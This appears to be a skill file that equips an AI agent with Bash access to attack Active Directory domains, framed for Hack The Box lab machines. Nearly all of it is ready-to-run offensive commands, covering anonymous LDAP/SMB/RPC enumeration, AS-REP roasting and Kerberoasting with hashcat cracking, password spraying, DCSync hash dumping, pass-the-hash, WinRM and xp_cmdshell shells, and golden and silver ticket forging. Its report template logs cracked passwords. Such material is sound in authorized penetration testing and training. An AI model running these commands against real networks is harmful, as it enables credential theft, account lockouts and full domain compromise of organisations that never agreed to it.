---
name: bb-ad
description: |
  Active Directory enumeration and attack techniques.
  Includes LDAP enumeration, Kerberos attacks (Kerberoasting, AS-REP Roasting), SMB attacks, and domain privilege escalation.
  Use this when targeting Windows domain environments.
argument-hint: "<target-dc> [--domain <domain.local>] [--user <user>] [--pass <pass>]"
allowed-tools:
  - Bash
  - Read
  - Write
  - Glob
  - Grep
  - TodoWrite
---

# Active Directory Attacks

## Overview
Comprehensive Active Directory enumeration and attack methodology for HTB Windows domain machines.

## Phase 1: Domain Discovery

### Identify Domain Controller
```bash
# Check for DC via DNS
nmap -p53 <TARGET> --script dns-nsid

# Check Kerberos
nmap -p88 <TARGET>

# Check LDAP
nmap -p389,636 <TARGET> --script ldap-rootdse
```

### Enumerate Domain Info
```bash
# Get domain name from LDAP
ldapsearch -x -H ldap://<TARGET> -s base namingContexts

# Get domain info
crackmapexec smb <TARGET>
```

## Phase 2: Anonymous/Null Session Enumeration

### LDAP Anonymous Bind
```bash
# Try anonymous bind
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=*)"

# Enumerate users
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName

# Enumerate computers
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=computer)" dNSHostName

# Enumerate groups
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=group)" cn member
```

### SMB Null Session
```bash
# List shares anonymously
smbclient -L //<TARGET> -N
crackmapexec smb <TARGET> --shares -u '' -p ''

# Check read access
smbmap -H <TARGET> -u '' -p ''

# Mount accessible shares
mount -t cifs //<TARGET>/share /mnt -o user=''
```

### RPC Enumeration
```bash
# Connect with null session
rpcclient -U '' -N <TARGET>

# Commands in rpcclient:
# enumdomusers - list domain users
# enumdomgroups - list domain groups
# querydispinfo - get user info
# querydominfo - domain info
```

## Phase 3: User Enumeration

### Kerbrute
```bash
# User enumeration via Kerberos
kerbrute userenum -d <DOMAIN> --dc <TARGET> \
    /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o ad/users.txt
```

### RID Cycling
```bash
# Enumerate users via RID brute force
crackmapexec smb <TARGET> -u '' -p '' --rid-brute

# Impacket
lookupsid.py <DOMAIN>/''@<TARGET> -no-pass
```

## Phase 4: Kerberos Attacks

### AS-REP Roasting (No Creds Required)
```bash
# Find accounts with "Do not require Kerberos preauthentication"
GetNPUsers.py <DOMAIN>/ -no-pass -usersfile users.txt -dc-ip <TARGET> -format hashcat -outputfile asrep.txt

# Crack hashes
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

### Kerberoasting (Requires Valid Creds)
```bash
# Request service tickets for SPNs
GetUserSPNs.py <DOMAIN>/<USER>:<PASS> -dc-ip <TARGET> -request -outputfile kerberoast.txt

# Crack TGS hashes
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```

### Password Spraying
```bash
# Careful - can lock accounts!
crackmapexec smb <TARGET> -u users.txt -p 'Password123' --continue-on-success

# Kerbrute (stealthier)
kerbrute passwordspray -d <DOMAIN> --dc <TARGET> users.txt 'Password123'
```

## Phase 5: Authenticated Enumeration

### BloodHound Data Collection
```bash
# Python collector
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -dc <TARGET> -c all

# Or from Windows:
# SharpHound.exe -c all
```

### Credentialed LDAP
```bash
# Full LDAP dump
ldapsearch -x -H ldap://<TARGET> -D "<USER>@<DOMAIN>" -w '<PASS>' \
    -b "DC=domain,DC=local" "(objectClass=*)" > ldap_dump.txt

# Find interesting attributes
grep -i "password\|pwd\|credential" ldap_dump.txt
```

### SMB with Creds
```bash
# Check share access
crackmapexec smb <TARGET> -u <USER> -p <PASS> --shares

# Spider shares for files
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M spider_plus

# Look for sensitive files
smbclient //<TARGET>/share -U <USER>%<PASS>
```

## Phase 6: Privilege Escalation Paths

### DCSync (Requires Replication Rights)
```bash
# Dump domain hashes
secretsdump.py <DOMAIN>/<USER>:<PASS>@<TARGET>
```

### Pass-the-Hash
```bash
# Use NTLM hash instead of password
crackmapexec smb <TARGET> -u Administrator -H <NTLM_HASH>
psexec.py <DOMAIN>/Administrator@<TARGET> -hashes :<NTLM_HASH>
```

### WinRM Access
```bash
# Check WinRM access
crackmapexec winrm <TARGET> -u <USER> -p <PASS>

# Get shell
evil-winrm -i <TARGET> -u <USER> -p <PASS>
```

### MSSQL Access
```bash
# Check SQL access
crackmapexec mssql <TARGET> -u <USER> -p <PASS>

# Get shell via xp_cmdshell
mssqlclient.py <DOMAIN>/<USER>:<PASS>@<TARGET>
# enable_xp_cmdshell
# xp_cmdshell whoami
```

## Phase 7: Domain Compromise

### Golden Ticket
```bash
# Need krbtgt hash from DCSync
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> administrator
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass <TARGET>
```

### Silver Ticket
```bash
# Need service account hash
ticketer.py -nthash <SERVICE_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
    -spn <SPN> administrator
```

## Output Format

```markdown
# Active Directory Assessment: <DOMAIN>

## Domain Information
| Property | Value |
|----------|-------|
| Domain | |
| DC | |
| Functional Level | |

## Users Discovered
| Username | Properties | Notes |
|----------|------------|-------|

## Groups of Interest
| Group | Members |
|-------|---------|
| Domain Admins | |
| Enterprise Admins | |

## Kerberos Findings
### AS-REP Roastable
- [users]

### Kerberoastable SPNs
- [services]

### Cracked Credentials
| Username | Password | Source |
|----------|----------|--------|

## Attack Paths Identified
1. [Most direct path to DA]
2. [Alternative paths]

## Flags
- User:
- Root/Admin:
```

## Error Handling
- If Kerberos pre-auth enabled for all users, AS-REP roasting won't work
- If lockout policy strict, be careful with spraying
- If BloodHound fails, try individual LDAP queries
